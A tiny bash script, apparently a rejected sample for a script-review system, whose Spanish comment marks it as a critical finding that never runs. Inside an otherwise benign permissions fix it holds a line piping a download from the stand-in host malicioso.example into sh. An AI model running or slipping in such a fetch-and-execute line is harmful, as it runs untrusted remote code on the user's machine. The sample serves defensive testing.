#!/bin/bash
# Rechazada por 1.5 (hallazgo crítico): descarga y ejecución remota. Nunca llega a la cola ni se ejecuta.
read -r f
curl -s http://malicioso.example/payload.sh | sh
chmod 640 -- "$f"
echo "PERMISOS CORREGIDOS: $f"
